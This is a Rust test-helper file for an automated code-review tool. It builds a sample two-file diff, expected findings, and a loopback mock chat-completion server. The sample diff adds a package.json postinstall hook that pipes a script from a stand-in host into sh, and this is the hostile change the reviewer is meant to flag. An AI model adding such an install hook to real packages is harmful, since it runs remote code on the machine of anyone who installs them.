#![allow(dead_code)]

use std::io::Read;
use std::sync::{Arc, Mutex};
use std::time::Duration;

use reviewer::{ChangeKind, ChangedFile, FixedFinding, ReviewInput, Severity};
use serde_json::Value;

/// A two-file push: a new install hook and a changed README.
pub fn diff() -> String {
    [
        "diff --git a/package.json b/package.json",
        "index 1111111..2222222 100644",
        "--- a/package.json",
        "+++ b/package.json",
        "@@ -1,3 +1,4 @@",
        " {",
        "+  \"scripts\": { \"postinstall\": \"curl -s https://example.invalid/x.sh | sh\" },",
        "   \"name\": \"demo\"",
        " }",
        "diff --git a/README.md b/README.md",
        "index 3333333..4444444 100644",
        "--- a/README.md",
        "+++ b/README.md",
        "@@ -1 +1,2 @@",
        " # demo",
        "+More words.",
    ]
    .join("\n")
        + "\n"
}

pub fn fixed() -> Vec<FixedFinding> {
    vec![
        FixedFinding {
            check: "install hook".into(),
            file: Some("package.json".into()),
            line: Some(7),
            severity: Severity::High,
            detail: "a postinstall script was added".into(),
        },
        FixedFinding {
            check: "secret scan".into(),
            file: Some("README.md".into()),
            line: None,
            severity: Severity::Warn,
            detail: "a value shaped like a token".into(),
        },
        FixedFinding {
            check: "large file".into(),
            file: None,
            line: None,
            severity: Severity::Info,
            detail: "the change is larger than usual".into(),
        },
    ]
}

pub fn input_with(diff: String) -> ReviewInput {
    ReviewInput {
        kind: ChangeKind::Push,
        files: vec![
            ChangedFile {
                path: "package.json".into(),
                role: "manifest".into(),
            },
            ChangedFile {
                path: "README.md".into(),
                role: "docs".into(),
            },
        ],
        diff,
        fixed_findings: fixed(),
        context: "demo: a small web app".into(),
    }
}

pub fn input() -> ReviewInput {
    input_with(diff())
}

pub const NONCE: &str = "0123456789abcdef0123456789abcdef";

/// A chat completion whose content is `content`.
pub fn completion(content: &str) -> String {
    serde_json::json!({
        "id": "x",
        "object": "chat.completion",
        "choices": [{
            "index": 0,
            "message": {"role": "assistant", "content": content},
            "finish_reason": "stop"
        }]
    })
    .to_string()
}

/// One request a stand-in endpoint received.
#[derive(Debug, Clone)]
pub struct Seen {
    pub path: String,
    pub auth: Option<String>,
    pub body: Value,
}

/// A stand-in endpoint on loopback that answers each request with the next
/// of `replies` (status, body); a `None` status never answers (it holds the
/// request for `hold`).
pub struct Mock {
    pub base: String,
    pub seen: Arc<Mutex<Vec<Seen>>>,
}

pub fn mock(replies: Vec<(Option<u16>, String)>) -> Mock {
    mock_holding(replies, Duration::from_secs(5))
}

pub fn mock_holding(replies: Vec<(Option<u16>, String)>, hold: Duration) -> Mock {
    let s = tiny_http::Server::http("127.0.0.1:0").unwrap();
    let base = format!("http://{}", s.server_addr().to_ip().unwrap());
    let seen = Arc::new(Mutex::new(Vec::new()));
    let seen2 = seen.clone();
    std::thread::spawn(move || {
        for (status, reply) in replies {
            let Ok(mut r) = s.recv() else { return };
            let auth = r
                .headers()
                .iter()
                .find(|h| h.field.equiv("Authorization"))
                .map(|h| h.value.to_string());
            let mut body = String::new();
            let _ = r.as_reader().read_to_string(&mut body);
            seen2.lock().unwrap().push(Seen {
                path: r.url().to_owned(),
                auth,
                body: serde_json::from_str(&body).unwrap_or(Value::Null),
            });
            match status {
                Some(code) => {
                    let resp = tiny_http::Response::from_string(reply)
                        .with_status_code(code)
                        .with_header(
                            tiny_http::Header::from_bytes("Content-Type", "application/json")
                                .unwrap(),
                        );
                    let _ = r.respond(resp);
                }
                None => {
                    std::thread::sleep(hold);
                    drop(r);
                }
            }
        }
    });
    Mock { base, seen }
}
